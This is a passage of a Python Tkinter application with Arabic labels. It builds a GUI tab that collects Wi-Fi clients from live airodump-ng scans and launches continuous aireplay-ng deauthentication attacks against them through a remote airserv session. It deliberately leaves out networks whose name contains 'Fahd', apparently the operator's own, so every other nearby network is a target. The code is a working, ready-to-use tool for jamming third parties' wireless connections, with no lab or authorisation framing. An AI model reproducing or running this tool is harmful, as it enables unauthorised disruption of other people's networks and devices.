'')}_{int(time.time())}.csv",\n                                                filetypes=[("CSV files", "*.csv"), ("All files", "*.*")])\n        if filename:\n            if self.ap_manager.export_airodump_results_to_csv(ap_id, selected_freq, filename):\n                messagebox.showinfo("تصدير", f"تم تصدير نتائج airodump-ng إلى {filename}")\n            else:\n                messagebox.showerror("خطأ", "فشل تصدير نتائج airodump-ng.")\n\n    # --- Tab 4: Aireplay-ng Attack ---
    def _create_aireplay_attack_tab(self):\
        control_frame = ttk.LabelFrame(self.aireplay_attack_frame, text="خيارات هجوم Aireplay-ng")
        control_frame.pack(padx=10, pady=10, fill="x")

        ttk.Label(control_frame, text="اختر نقطة وصول (من المسح النشط):").grid(row=0, column=0, padx=5, pady=2, sticky="w")
        self.aireplay_ap_combobox = ttk.Combobox(control_frame, state="readonly", width=30)
        self.aireplay_ap_combobox.grid(row=0, column=1, padx=5, pady=2, sticky="ew")
        self.aireplay_ap_combobox.bind("<<ComboboxSelected>>", self._on_aireplay_ap_select)

        ttk.Label(control_frame, text="اختر التردد:").grid(row=1, column=0, padx=5, pady=2, sticky="w")
        self.aireplay_freq_combobox = ttk.Combobox(control_frame, state="readonly", width=30)
        self.aireplay_freq_combobox.grid(row=1, column=1, padx=5, pady=2, sticky="ew")

        ttk.Label(control_frame, text="واجهة المراقبة المحلية (Kali):").grid(row=2, column=0, padx=5, pady=2, sticky="w")
        self.kali_monitor_interface_entry = ttk.Entry(control_frame, width=30)
        self.kali_monitor_interface_entry.grid(row=2, column=1, padx=5, pady=2, sticky="ew")
        self.kali_monitor_interface_entry.insert(0, "wlan0mon") # Default, user must verify/change

        ttk.Label(control_frame, text="عدد حزم Deauth:").grid(row=3, column=0, padx=5, pady=2, sticky="w")
        self.deauth_packets_entry = ttk.Entry(control_frame, width=30)
        self.deauth_packets_entry.grid(row=3, column=1, padx=5, pady=2, sticky="ew")
        self.deauth_packets_entry.insert(0, "0") # 0 for continuous

        self.aireplay_start_button = ttk.Button(control_frame, text="بدء الهجوم", command=self._start_aireplay_attack)
        self.aireplay_start_button.grid(row=0, column=2, padx=10, pady=2)
        self.aireplay_stop_button = ttk.Button(control_frame, text="إيقاف الهجوم", command=self._stop_aireplay_attack, state="disabled")
        self.aireplay_stop_button.grid(row=1, column=2, padx=10, pady=2)

        # Display of detected APs and Clients (from airodump-ng live data)
        clients_frame = ttk.LabelFrame(self.aireplay_attack_frame, text="الشبكات والعملاء المكتشفون (باستثناء 'Fahd')")
        clients_frame.pack(padx=10, pady=10, fill="both", expand=True)

        self.aireplay_clients_tree = ttk.Treeview(clients_frame, columns=("AP_ESSID", "AP_BSSID", "Client_MAC", "Client_Signal"), show="headings")
        self.aireplay_clients_tree.heading("AP_ESSID", text="اسم الشبكة (ESSID)")
        self.aireplay_clients_tree.heading("AP_BSSID", text="ماك الشبكة (BSSID)")
        self.aireplay_clients_tree.heading("Client_MAC", text="ماك العميل")
        self.aireplay_clients_tree.heading("Client_Signal", text="إشارة العميل (dBm)")

        self.aireplay_clients_tree.column("AP_ESSID", width=150)
        self.aireplay_clients_tree.column("AP_BSSID", width=120)
        self.aireplay_clients_tree.column("Client_MAC", width=120)
        self.aireplay_clients_tree.column("Client_Signal", width=100)

        self.aireplay_clients_tree.pack(fill="both", expand=True)
        self.aireplay_clients_tree.bind("<<TreeviewSelect>>", self._on_aireplay_client_select)

        scrollbar_aireplay_clients = ttk.Scrollbar(clients_frame, orient="vertical", command=self.aireplay_clients_tree.yview)
        self.aireplay_clients_tree.configure(yscrollcommand=scrollbar_aireplay_clients.set)
        scrollbar_aireplay_clients.pack(side="right", fill="y")

        # Display of launched aireplay-ng commands
        commands_frame = ttk.LabelFrame(self.aireplay_attack_frame, text="أوامر Aireplay-ng المنفذة")
        commands_frame.pack(padx=10, pady=10, fill="both", expand=True)

        self.aireplay_commands_text = scrolledtext.ScrolledText(commands_frame, wrap=tk.WORD, width=80, height=10)
        self.aireplay_commands_text.pack(fill="both", expand=True)
        self.aireplay_commands_text.config(state="disabled")

        self._populate_aireplay_ap_combobox()

    def _populate_aireplay_ap_combobox(self):
        # This combobox should reflect the currently active airserv/airodump scan
        # Or, if no scan is active, it should list all APs from DB
        aps = self.db_manager.get_access_points()
        self.aireplay_ap_map = {f"{ap[1]} ({ap[2]})": ap[0] for ap in aps}
        self.aireplay_ap_combobox["values"] = list(self.aireplay_ap_map.keys())
        
        if self.current_airserv_ap_id:
            ap_data = self.db_manager.get_access_point_by_id(self.current_airserv_ap_id)
            if ap_data:
                selected_ap_text = f"{ap_data[1]} ({ap_data[2]})"
                self.aireplay_ap_combobox.set(selected_ap_text)
                self._on_aireplay_ap_select()
        elif aps:
            self.aireplay_ap_combobox.set(list(self.aireplay_ap_map.keys())[0])
            self._on_aireplay_ap_select()

    def _on_aireplay_ap_select(self, event=None):
        selected_ap_text = self.aireplay_ap_combobox.get()
        if not selected_ap_text:
            self.aireplay_freq_combobox["values"] = []
            self.aireplay_freq_combobox.set("")
            return

        ap_id = self.aireplay_ap_map[selected_ap_text]
        radios = self.ap_manager.get_ap_radios(ap_id)
        self.aireplay_radio_map = radios
        self.aireplay_freq_combobox["values"] = list(radios.keys())
        
        if self.current_airserv_frequency and ap_id == self.current_airserv_ap_id:
            self.aireplay_freq_combobox.set(self.current_airserv_frequency)
        elif radios:
            self.aireplay_freq_combobox.set(list(radios.keys())[0])
        else:
            self.aireplay_freq_combobox.set("")
            messagebox.showwarning("تحذير", "لم يتم العثور على واجهات راديو على نقطة الوصول المحددة.")
        
        self._update_aireplay_clients_list() # Update clients based on selected AP/Freq

    def _update_aireplay_clients_list(self):
        self.aireplay_clients_tree.delete(*self.aireplay_clients_tree.get_children())
        
        if not self.airodump_live_data:
            return

        for (ap_ssid, ap_bssid, ap_channel), clients in self.airodump_live_data.items():
            # Apply the exclusion: networks that do NOT contain "Fahd" in their ESSID
            if ap_ssid and "Fahd" not in ap_ssid:
                for client in clients:
                    self.aireplay_clients_tree.insert("", "end", values=(
                        ap_ssid, ap_bssid, client['Station MAC'], client['Signal']
                    ))

    def _on_aireplay_client_select(self, event=None):
        # This function can be used to pre-fill fields if needed, or just for selection feedback
        selected_item = self.aireplay_clients_tree.focus()
        if selected_item:
            values = self.aireplay_clients_tree.item(selected_item, "values")
            # values: (AP_ESSID, AP_BSSID, Client_MAC, Client_Signal)
            # You could, for example, display the selected client's info in a label
            print(f"Selected client for attack: AP_BSSID={values[1]}, Client_MAC={values[2]}")

    def _start_aireplay_attack(self):
        selected_ap_text = self.aireplay_ap_combobox.get()
        selected_freq = self.aireplay_freq_combobox.get()
        kali_monitor_interface = self.kali_monitor_interface_entry.get()
        deauth_packets = self.deauth_packets_entry.get()

        if not all([selected_ap_text, selected_freq, kali_monitor_interface, deauth_packets]):
            messagebox.showerror("خطأ", "الرجاء اختيار نقطة وصول وتردد، وتحديد واجهة المراقبة المحلية وعدد حزم Deauth.")
            return
        
        try:
            deauth_packets = int(deauth_packets)
        except ValueError:
            messagebox.showerror("خطأ", "عدد حزم Deauth يجب أن يكون رقمًا صحيحًا.")
            return

        if not self.current_airserv_ap_id or self.current_airserv_ap_id != self.aireplay_ap_map[selected_ap_text] or \
           not self.current_airserv_frequency or self.current_airserv_frequency != selected_freq:
            messagebox.showwarning("تحذير", "يجب أن يكون هناك مسح Airserv-ng/Airodump-ng نشط لنقطة الوصول والتردد المحددين قبل بدء الهجوم.")
            return

        selected_items = self.aireplay_clients_tree.selection()
        if not selected_items:
            messagebox.showerror("خطأ", "الرجاء تحديد عميل واحد على الأقل لشن الهجوم عليه.")
            return

        ap_id = self.aireplay_ap_map[selected_ap_text]
        remote_ip = self.current_airserv_remote_ip
        remote_port = self.current_airserv_port

        self.aireplay_start_button.config(state="disabled")
        self.aireplay_stop_button.config(state="normal")
        self.aireplay_commands_text.config(state="normal")
        self.aireplay_commands_text.insert(tk.END, f"بدء هجوم Aireplay-ng على {len(selected_items)} عميل(عملاء)...\\n")
        self.aireplay_commands_text.config(state="disabled")

        for item_id in selected_items:
            values = self.aireplay_clients_tree.item(item_id, "values")
            ap_essid, ap_bssid, client_mac, _ = values

            # Generate and launch aireplay-ng command
            # aireplay-ng --deauth <packets> -a <AP_BSSID> -c <Client_MAC> <monitor_interface>
            command_to_launch = f"aireplay-ng --deauth {deauth_packets} -a {ap_bssid} -c {client_mac} {kali_monitor_interface}"
            
            # Add comment with network name
            commented_command = f"# {ap_essid} ({ap_bssid}) -> {client_mac}\n{command_to_launch}"

            self.aireplay_commands_text.config(state="normal")
            self.aireplay_commands_text.insert(tk.END, f"إطلاق الأمر: {commented_command}\\n")
            self.aireplay_commands_text.config(state="disabled")
            self.aireplay_commands_text.see(tk.END)

            def aireplay_callback(status, data):
                self.root.after(0, lambda: self._update_aireplay_output(status, data, ap_essid, ap_bssid, client_mac))

            self.ap_manager.start_aireplay_ng_attack(ap_id, selected_freq, remote_ip, remote_port, ap_bssid, client_mac, "deauth", deauth_packets, aireplay_callback)

    def _update_aireplay_output(self, status, data, ap_essid, ap_bssid, client_mac):
        self.aireplay_commands_text.config(state="normal")
        if status == "LiveOutput":
            self.aireplay_commands_text.insert(tk.END, f"[stdout] ({ap_essid}/{client_mac}): {data}\\n")
        elif status == "LiveError":
            self.aireplay_commands_text.insert(tk.END, f"[stderr] ({ap_essid}/{client_mac}): {data}\\n")
        elif status == "Finished":
            self.aireplay_commands_text.insert(tk.END, f"تم إنهاء هجوم Aireplay-ng على {client_mac} بنجاح.\\n")
            # Check if all attacks are finished to re-enable buttons
            if not self.ap_manager.aireplay_processes:
                self._reset_aireplay_buttons()
        elif status == "Error":
            self.aireplay_commands_text.insert(tk.END, f"خطأ في هجوم Aireplay-ng على {client_mac}: {data}\\n")
            # Check if all attacks are finished to re-enable buttons
            if not self.ap_manager.aireplay_processes:
                self._reset_aireplay_buttons()
        self.aireplay_commands_text.config(state="disabled")
        self.aireplay_commands_text.see(tk.END)

    def _stop_aireplay_attack(self):
        selected_ap_text = self.aireplay_ap_combobox.get()
        selected_freq = self.aireplay_freq_combobox.get()

        if not selected_ap_text or not selected_freq:
            messagebox.showerror("خطأ", "لا يوجد هجوم نشط لإيقافه.")
            return

        ap_id = self.aireplay_ap_map[selected_ap_text]
        
        # Stop all active aireplay processes for this AP/frequency
        stopped_count = 0
        for key in list(self.ap_manager.aireplay_processes.keys()):
            if key[0] == ap_id and key[1] == selected_freq:
                ap_bssid = key[2]
                client_mac = key[3]
                if self.ap_manager.stop_aireplay_ng_attack(ap_id, selected_freq, ap_bssid, client_mac):
                    self.aireplay_commands_text.config(state="normal")
                    self.aireplay_commands_text.insert(tk.END, f"تم إيقاف هجوم Aireplay-ng على {client_mac} بنجاح.\\n")
                    self.aireplay_commands_text.config(state="disabled")
                    self.aireplay_commands_text.see(tk.END)
                    stopped_count += 1
        
        if stopped_count > 0:
            messagebox.showinfo("إيقاف الهجوم", f"تم إيقاف {stopped_count} هجوم(هجمات) Aireplay-ng.")
        else:
            messagebox.showinfo("إيقاف الهجوم", "لم يتم العثور على هجمات Aireplay-ng نشطة لإيقافها.")

        self._reset_aireplay_buttons()

    def _reset_aireplay_buttons(self):
        self.aireplay_start_button.config(state="normal")
        self.aireplay_stop_button.config(state="disabled")

    def _on_closing(self):
        if messagebox.askokcancel("خروج", "هل أنت متأكد من رغبتك في الخروج؟ سيتم إغلاق جميع جلسات SSH وعمليات المسح والهجمات النشطة."):
            self.ap_manager.cleanup_all_sessions()
            self.db_manager.close()
            self.root.destroy()

if __name__ == "__main__":
    root = tk.Tk()
    app = APScannerApp(root)
    root.mainloop()